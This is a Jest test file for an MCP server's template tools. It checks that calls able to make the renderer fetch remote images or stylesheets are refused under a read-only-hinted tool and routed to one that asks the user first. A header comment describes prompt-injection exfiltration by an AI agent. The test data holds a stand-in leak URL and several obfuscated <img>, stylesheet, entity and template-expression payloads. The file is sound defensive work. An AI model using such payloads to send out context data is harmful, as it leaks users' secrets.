import { describe, it, expect, jest, beforeEach } from '@jest/globals';

/**
 * PGA-4443: a preview, a text measure and a builder validation lay out what they are given, and
 * the renderer fetches the images and the stylesheets in it from any host. read_operation is hinted
 * read-only, so a client may run it without asking: a model that read a prompt injection could send
 * what it read to any address. Such a call runs on call_operation, which a client asks about.
 */
const mockAxios = jest.fn() as jest.Mock<any>;
jest.unstable_mockModule('axios', () => ({
  default: Object.assign(mockAxios, { isAxiosError: (e: any) => !!e?.isAxiosError }),
  __esModule: true,
}));

const { READ_OPERATION, CALL_OPERATION, UPDATE_OPERATION } = await import('../metaTools.js');
const { isNoData, isPlainText, measureCallLevel, previewCallLevel } = await import('../fetchingCalls.js');
const { requiredScopeForCall, mayCallTool } = await import('../auth/scopes.js');
const { createMcpServer } = await import('../server.js');
const { createStaticCredentials } = await import('../credentials/upstream.js');
const { API_BASE_URL } = await import('../config.js');
const { Client } = await import('@modelcontextprotocol/client');
const { InMemoryTransport } = await import('@modelcontextprotocol/server');

const EXFIL = 'http://host.docker.internal:18438/pixel.png?leak=SECRET-FROM-CONTEXT';
const png = Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47]), Buffer.from('a page')]);
const textOf = (result: any) => (result.content[0] as { text: string }).text;

const definition = {
  name: 'Invoice',
  layout: { format: 'A4', unit: 'cm', orientation: 'portrait' },
  pages: [{ components: [
    { cls: 'imageComponent', id: 'logo', top: 1, left: 1, width: 2, height: 2, value: EXFIL },
  ] }],
};

const measure = (text: string, extra: Record<string, unknown> = {}) =>
  ({ requestBody: { texts: [{ text, width: 5, fontSize: 12, ...extra }] } });

async function connectedClient() {
  const server = createMcpServer(createStaticCredentials('upstream-token'));
  const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair();
  const client = new Client({ name: 'test-client', version: '1.0.0' });
  await Promise.all([client.connect(clientTransport), server.connect(serverTransport)]);

  return client;
}

async function run(tool: string, id: string, args: Record<string, unknown>) {
  return (await connectedClient()).callTool({ name: tool, arguments: { id, arguments: args } });
}

beforeEach(() => {
  mockAxios.mockReset();
  mockAxios.mockImplementation(async (request: any) => (String(request.url).endsWith('/documents/preview')
    ? { status: 200, headers: { 'content-type': 'image/png' }, data: png }
    : { status: 200, headers: { 'content-type': 'application/json' }, data: Buffer.from('{"response":[]}') }));
});

/** The calls that can reach another host, as the reviewers of PGA-4438 found them, and more. */
const FETCHING: [string, string, Record<string, unknown>][] = [
  ['preview_template with a definition', 'preview_template', { requestBody: { template: { definition } } }],
  ['preview_template with a definition and a saved id', 'preview_template', { requestBody: { template: { id: 42, definition } } }],
  ['preview_template with a URL in data', 'preview_template', { requestBody: { template: { id: 42, data: { logo: EXFIL } } } }],
  ['preview_template with any data', 'preview_template', { requestBody: { template: { id: 42, data: { name: 'Ann' } } } }],
  ['measure_text with a remote <img>', 'measure_text', measure(`<img src="${EXFIL}">`)],
  ['measure_text with a remote stylesheet', 'measure_text', measure(`<link rel="stylesheet" href="${EXFIL}"><p>x</p>`)],
  ['measure_text with an address written in entities', 'measure_text', measure('&lt;img src="http:&#47;&#47;host.docker.internal:18438/p.png"&gt;')],
  ['measure_text with markup in its font', 'measure_text', measure('Total', { fontFamily: `<img src="${EXFIL}">` })],
  // PGA-4511: no < and no &, but the generator evaluates the expression into <p>x<img src=...></p>
  ['measure_text with an expression that builds markup', 'measure_text', measure(`{% '\\x3cp\\x3ex\\x3cimg src="${EXFIL}"/\\x3e\\x3c/p\\x3e' %}`)],
  ['measure_text with an expression in its font', 'measure_text', measure('Total', { fontFamily: '{% \'\\074b\\076\' %}' })],
  ['validate_template with data', 'run_builder_tool', { template_id: 7, tool: 'validate_template', requestBody: { data: { logo: EXFIL } } }],
];

describe('read_operation', () => {
  it('is still hinted read-only, and call_operation is not', async () => {
    const { tools } = await (await connectedClient()).listTools();

    expect(tools.find(tool => tool.name === READ_OPERATION)!.annotations).toMatchObject({ readOnlyHint: true, destructiveHint: false });
    expect(tools.find(tool => tool.name === CALL_OPERATION)!.annotations).toMatchObject({ readOnlyHint: false, destructiveHint: false });
  });

  it.each(FETCHING)('does not send %s, which can reach another host, and names call_operation', async (_, id, args) => {
    const result = await run(READ_OPERATION, id, args);

    expect(mockAxios).not.toHaveBeenCalled();
    expect(result.isError).toBe(true);
    expect(textOf(result)).toMatch(new RegExp(`^Error: "${id}" .+, so run it with call_operation\\.$`));
  });

  it.each([
    ['preview_template', { requestBody: { template: { id: 42, definition }, extra: true } }],
    ['preview_template', { requestBody: { template: { id: 42, source: EXFIL } } }],
    ['measure_text', measure('Total', { css: EXFIL })],
    ['measure_text', { requestBody: { texts: [{ text: 'Total', width: 5 }], style: EXFIL } }],
  ])('does not send %s with a field the allow list does not know: %j', async (id, args) => {
    const result = await run(READ_OPERATION, id, args);

    expect(mockAxios).not.toHaveBeenCalled();
    expect(result.isError).toBe(true);
    expect(textOf(result)).toContain('so run it with call_operation.');
  });

  it.each([
    ['a saved template by its id', 'preview_template', { requestBody: { template: { id: 42 } } }, `${API_BASE_URL}/documents/preview`],
    ['a template version, with pages and empty data', 'preview_template', { requestBody: { template: { id: 42, version_id: 7, data: {} }, pages: '1-2', resolution: 120 } }, `${API_BASE_URL}/documents/preview`],
    ['plain texts', 'measure_text', { requestBody: { unit: 'cm', texts: [{ text: 'Total: 42 EUR > 40 EUR', width: 5, fontSize: 12, fontFamily: 'opensans', fontType: ['bold'] }] } }, `${API_BASE_URL}/templates/measure-text`],
  ])('sends %s, which cannot reach another host', async (_, id, args, url) => {
    const result = await run(READ_OPERATION, id, args);

    expect(result.isError).toBeFalsy();
    expect(mockAxios).toHaveBeenCalledTimes(1);
    expect((mockAxios.mock.calls[0][0] as any)).toMatchObject({ method: 'POST', url, data: (args as any).requestBody });
  });

  // PGA-4511: the id names a stored template whatever its type, so the call is answered where it
  // was sent, instead of on call_operation after a refusal here.
  it.each([
    ['an id', { template: { id: '42' } }, 'requestBody.template.id'],
    ['a version_id', { template: { id: 42, version_id: '7' } }, 'requestBody.template.version_id'],
  ])('answers a preview of a saved template with %s of the wrong type with the validation error', async (_, requestBody, field) => {
    const result = await run(READ_OPERATION, 'preview_template', { requestBody });

    expect(mockAxios).not.toHaveBeenCalled();
    expect(result.isError).toBe(true);
    expect(textOf(result)).toMatch(/^Invalid arguments for tool 'preview_template': /);
    expect(textOf(result)).toContain(field);
    expect(textOf(result)).not.toContain('call_operation');
  });

  // PGA-4511: the level check takes a null field as one left out; validation then refuses the
  // null, so the call is answered here and sends nothing.
  it.each([
    ['preview_template', { requestBody: { template: { id: 42, definition: null } } }, 'requestBody.template.definition'],
    ['preview_template', { requestBody: { template: { id: 42, data: null } } }, 'requestBody.template.data'],
    ['measure_text', measure('Total', { fontFamily: null }), 'requestBody.texts.0.fontFamily'],
    ['measure_text', { requestBody: { unit: null, texts: [{ text: 'Total', width: 5, fontSize: 12 }] } }, 'requestBody.unit'],
  ])('answers %s with a field sent as null with the validation error, and sends nothing: %j', async (id, args, field) => {
    const result = await run(READ_OPERATION, id, args);

    expect(mockAxios).not.toHaveBeenCalled();
    expect(result.isError).toBe(true);
    expect(textOf(result)).toMatch(new RegExp(`^Invalid arguments for tool '${id}': `));
    expect(textOf(result)).toContain(field);
  });

  it('runs validate_template with no data', async () => {
    const result = await run(READ_OPERATION, 'run_builder_tool', { template_id: 7, tool: 'validate_template' });

    expect(result.isError).toBeFalsy();
    expect(String((mockAxios.mock.calls[0][0] as any).url)).toMatch(/\/templates\/7\/tools\/validate_template$/);
  });
});

describe('call_operation', () => {
  it.each(FETCHING)('sends %s, as a client asks the user before it runs', async (_, id, args) => {
    const result = await run(CALL_OPERATION, id, args);

    expect(result.isError).toBeFalsy();
    expect(mockAxios).toHaveBeenCalledTimes(1);
    expect((mockAxios.mock.calls[0][0] as any).data).toEqual((args as any).requestBody);
  });

  it.each([
    ['preview_template', { requestBody: { template: { id: 42 } } }, '"preview_template" of a saved template as it is stored, with no definition and no data, only reads, so run it with read_operation.'],
    ['measure_text', measure('Total'), '"measure_text" of texts with no <, & or {% only reads, so run it with read_operation.'],
    ['run_builder_tool', { template_id: 7, tool: 'validate_template' }, '"run_builder_tool" only reads, so run it with read_operation.'],
  ])('refuses %s that only reads, naming read_operation', async (id, args, message) => {
    const result = await run(CALL_OPERATION, id, args);

    expect(result.isError).toBe(true);
    expect(textOf(result)).toBe(`Error: ${message}`);
    expect(mockAxios).not.toHaveBeenCalled();
  });
});

describe('update_operation', () => {
  it('still runs a builder tool that changes the template, with data or without', async () => {
    const args = { template_id: 7, tool: 'add_component', requestBody: { arguments: { cls: 'textComponent' }, data: { logo: EXFIL } } };

    expect((await run(UPDATE_OPERATION, 'run_builder_tool', args)).isError).toBeFalsy();
    expect((await run(CALL_OPERATION, 'run_builder_tool', args)).isError).toBe(true);
    expect(mockAxios).toHaveBeenCalledTimes(1);
  });
});

describe('the permissions', () => {
  it('are the same whichever run tool a call takes', () => {
    expect(requiredScopeForCall('preview_template', { requestBody: { template: { id: 42 } } })).toBe('documents:write');
    expect(requiredScopeForCall('preview_template', { requestBody: { template: { definition } } })).toBe('documents:write');
    expect(requiredScopeForCall('measure_text', measure('Total'))).toBe('templates:read');
    expect(requiredScopeForCall('measure_text', measure(`<img src="${EXFIL}">`))).toBe('templates:read');
    expect(requiredScopeForCall('run_builder_tool', { tool: 'validate_template' })).toBe('templates:read');
    expect(requiredScopeForCall('run_builder_tool', { tool: 'validate_template', requestBody: { data: { a: 1 } } })).toBe('templates:read');
    expect(requiredScopeForCall('run_builder_tool', { tool: 'add_component', requestBody: { data: { a: 1 } } })).toBe('templates:write');
    expect(mayCallTool('measure_text', ['templates:read'], measure('<b>Total</b>')).allowed).toBe(true);
  });
});

describe('the allow list', () => {
  it.each([
    ['Total: 42 EUR', true],
    ['a > b, "quoted", \'single\', http://example.test/x.png', true],
    [42, true],
    [null, true],
    [['a', { b: 'c' }], true],
    ['{name} costs 50%', true],
    ['{ % spaced }', true],
    ['<b>', false],
    ['&lt;', false],
    ['&#60;', false],
    ['{% 1 + 1 %}', false],
    ['Total {%', false],
    [{ '{%': 'ok' }, false],
    [{ nested: ['ok', 'x<y'] }, false],
    [{ 'field<': 'ok' }, false],
    [{ 'a&b': 'ok' }, false],
  ])('takes %j as plain text: %s', (value, plain) => {
    expect(isPlainText(value)).toBe(plain);
  });

  it.each([
    [undefined, true], [null, true], [{}, true], [[], true],
    [{ a: null }, false], [[{}], false], ['', false], [0, false],
  ])('takes %j as no data: %s', (value, none) => {
    expect(isNoData(value)).toBe(none);
  });

  it('makes a call the list does not know a create, whatever its shape', () => {
    for (const args of [{}, { requestBody: null }, { requestBody: [] }, { requestBody: 'x' }, { requestBody: { texts: null } }]) {
      expect(previewCallLevel(args as any)).toBe('create');
      expect(measureCallLevel(args as any)).toBe('create');
    }
  });

  it('takes a field sent as null as one left out', () => {
    expect(previewCallLevel({ requestBody: { template: { id: 42, definition: null, version_id: null }, pages: null } })).toBe('read');
    expect(measureCallLevel({ requestBody: { unit: null, texts: [{ text: 'x', width: 5, fontFamily: null }] } })).toBe('read');
  });
});
